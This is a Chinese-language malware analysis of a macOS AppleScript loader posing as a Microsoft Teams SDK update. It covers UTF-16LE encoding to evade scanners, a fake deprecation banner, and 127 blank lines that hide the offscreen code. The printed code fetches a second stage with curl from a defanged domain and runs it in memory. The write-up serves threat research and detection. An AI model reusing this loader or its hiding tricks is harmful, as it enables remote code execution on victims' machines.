# [sample] macOS MSTeamsUpdate.scpt UTF-16LE 编码与 127 行空白视口推挤脚本编辑器欺骗实样（d9e50d12）

* **攻击类型**：macOS 脚本编辑器视口推挤社会工程投递（`MSTeamsUpdate-AppleScript-Loader`） · UTF-16LE 编码规避纯 ASCII 静态扫描 + 假冒 Microsoft Teams SDK 更新通告与官方微软文档掩护 + 127 行空白推挤隐藏屏外 `curl -L -k` 远程载荷执行
* **活跃时间与地区**：`2025-11-20` 首次捕获（MalwareBazaar 在野 macOS 样本池） · 原样本档案未披露具体受害地区、实际感染规模与涉案金额等定量指标
* **涉事软件与样本**：
  * **恶意家族与投递文件名**：`MSTeamsUpdate-AppleScript-Loader` / `MSTeamsUpdate.scpt`（`2,228` 字节，UTF-16LE BOM `FF FE` 纯文本 AppleScript，共 `145` 行）
  * **仿冒身份与掩护跳转目标**：仿冒 `Microsoft Teams SDK` 弃用升级提示；运行时先静默打开合法微软文档页 `https://learn.microsoft.com/en-us/microsoftteams/platform/whats-new` 转移注意力
  * **远端二阶段拉取端点（已去活）**：`hxxps://support[.]teams-live[.]org/087636/check`
  * **SHA-256 哈希**：
    * 解包脚本 `MSTeamsUpdate.scpt`：`d9e50d12d6ea10ec1a8d4d8a7dc205ab2d6209b6ec432967eb14ccba28925495`
    * 原始加密归档 `.zip`（`846` 字节）：`850fcc039311e885bd81e0b5891f64d70ce46f568446d558083e9748edfa29bd`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/MSTeamsUpdate-AppleScript-Loader_d9e50d12d6ea_d9e50d12d6ea10ec1a8d4d8a7dc205ab2d6209b6ec432967eb14ccba28925495.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/MSTeamsUpdate-AppleScript-Loader_d9e50d12d6ea10ec.scpt`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：投递伪装 Teams SDK 更新的 UTF-16LE AppleScript 文件

* **行为序列与强迫交互**：
  1. 攻击者将 `MSTeamsUpdate.scpt` 作为 Microsoft Teams SDK 升级脚本投递给开发者或企业 macOS 用户。
  2. 文件采用带 BOM 头（`0xFF 0xFE`）的 UTF-16LE 编码存储，导致仅依赖单字节 ASCII 关键字提取的传统静态检测规则扫描结果为空。
  3. 受害者双击 `.scpt` 文件后，macOS 默认在原生「脚本编辑器」（Script Editor）窗口中打开该文档；整个脚本不包含任何 TCC 隐私授权窗口或伪造系统密码弹窗。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段外部聊天或邮件分发话术（文件名 `MSTeamsUpdate.scpt` 直接冒充微软 Teams 客户端更新脚本）。

#### 阶段 2：首屏展示假升级通告与微软官方链接，127 行空白视口推挤隐匿恶意代码

* **行为序列与强迫交互**：
  1. 脚本编辑器首屏（第 1–15 行）展示带 emoji（`🎦`、`▶️`）的 `#` 号横幅注释，宣称当前 Teams SDK 版本已弃用，诱导用户点击脚本编辑器顶部原生的「▶️ 运行」按钮完成升级。
  2. 紧跟在横幅下方的是指向微软官方更新日志页面 `learn.microsoft.com` 的合法跳转代码（第 13–15 行），即使具备一定技术背景的开发者快速浏览首屏，也极易误判其为无害的文档打开脚本。
  3. 第 16–142 行连续插入整整 **127 行纯空白行**，利用「视口推挤」（Viewport Push-Down）将第 143–145 行的真实恶意指令完全压出默认编辑器窗口可视区域之外。
* **真实诱骗原话 / 界面文案**：

> **【脚本编辑器首屏 `#` 注释横幅原话（`MSTeamsUpdate.scpt` 第 1–11 行实测提取）】**
> * `"🎦 Microsoft Teams SDK to newer versions"`（🎦 更新 Microsoft Teams SDK 至新版）
> * `"Your current Microsoft Teams SDK version is deprecated."`（您当前的 Microsoft Teams SDK 版本已弃用。）
> * `"Microsoft Teams SDK allows developers to integrate Teams's video conferencing features info applications for enhanced communication and collaboration."`（Microsoft Teams SDK 允许开发者将 Teams 视频会议功能集成至应用中，以增强沟通与协作。）
> * `"To ensure optimal performance, security, and access to new features, please update to the latest version by pressing the ▶️ start button."`（为确保最佳性能、安全性并获取新功能，请点击 ▶️ 开始按钮更新至最新版本。）

#### 阶段 3：点击运行后后台开窗掩护，屏外静默拉取二阶段并无文件执行

* **行为序列与强迫交互**：
  1. 受害者点击脚本编辑器「运行」按钮后，第 15 行首先调用 `do shell script "open -g ..."` 打开官方 `https://learn.microsoft.com/en-us/microsoftteams/platform/whats-new` 网页作为正常更新反馈掩护。
  2. 紧接着屏外第 143–145 行将变量 `fix_url` 指向仿冒域名 `hxxps://support[.]teams-live[.]org/087636/check`，调用 `do shell script "curl -L -k ..."`（带 `-L` 跟随重定向与 `-k` 忽略 TLS 证书校验）将远端二阶段脚本读入变量 `sc`。
  3. 最后直接通过 `run script sc` 在脚本解释器上下文内存中无文件执行二阶段载荷。注：二阶段脚本位于远端端点且未落盘于本 `.scpt` 样本内，其后续窃密或持久化行为不在当前静态字节取证范围内。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（屏外代码无前台提示文案，仅借官方微软文档页面分散注意力）。

---

### 真实样本静态逆向与代码对抗特征

* **UTF-16LE 编码与 127 行空白视口推挤对抗特征**：
  * 文件头魔数为 `fffe230023002300`（UTF-16LE BOM + `###`），全文件 `2,228` 字节、共 `145` 行；其中第 16–142 行共计 `127` 行连续空白行，与首屏注释形成强视觉隔离，规避人工代码初审与纯 ASCII 正则扫描。
* **脚本首屏掩护与屏外远端加载代码片段（UTF-16LE 解码提取自 `MSTeamsUpdate.scpt`，恶意域已去活）**：
  ```applescript
  -- 第 13–15 行：首屏可见的合法文档掩护逻辑
  -- Microsoft Teams Live SDK update
  set MicrosoftTeams to "https://learn.microsoft.com/en-us/microsoftteams/platform/whats-new"
  do shell script "open -g " & quoted form of MicrosoftTeams

  -- （第 16–142 行：127 行连续空白行，将下方代码推出编辑器首屏视口）

  -- 第 143–145 行：屏外远端拉取与内存解释执行
  set fix_url to "hxxps://support[.]teams-live[.]org/087636/check"
  set sc to do shell script "curl -L -k \"" & fix_url & "\""
  run script sc
  ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇由原样本归档记录及本地实样 UTF-16LE 解码静态逆向整理）
* **真实下载样本**：
  * **来源池**：MalwareBazaar 本地 macOS 样本库 · SHA-256：`d9e50d12d6ea10ec1a8d4d8a7dc205ab2d6209b6ec432967eb14ccba28925495`（加密归档 `.zip` SHA-256：`850fcc039311e885bd81e0b5891f64d70ce46f568446d558083e9748edfa29bd`）
  * **本地样本总库原始归档**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/MSTeamsUpdate-AppleScript-Loader_d9e50d12d6ea_d9e50d12d6ea10ec1a8d4d8a7dc205ab2d6209b6ec432967eb14ccba28925495.zip`
  * **本地样本总库解包实样**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/MSTeamsUpdate-AppleScript-Loader_d9e50d12d6ea10ec.scpt`
  * **本地历史归档路径**：[MSTeamsUpdate.scpt](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/d9e50d12d6ea10ec/MSTeamsUpdate.scpt)（原始归档：`c:\my_huawei\端安全检测智能体\无障碍权限诱导攻击\datasets\mac\malware\malwarebazaar\d9e50d12d6ea10ec1a8d4d8a7dc205ab2d6209b6ec432967eb14ccba28925495.zip`）
